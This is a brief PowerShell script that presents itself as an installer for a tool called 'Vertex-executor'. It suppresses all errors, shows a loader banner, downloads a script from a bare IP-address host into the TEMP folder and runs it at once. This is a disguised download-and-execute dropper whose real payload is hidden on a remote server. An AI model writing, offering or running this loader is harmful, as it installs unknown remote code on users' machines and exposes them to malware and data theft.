# Vertex-executor installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Vertex-executor loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Vertex-executor.ps1' -OutFile $p
& $p
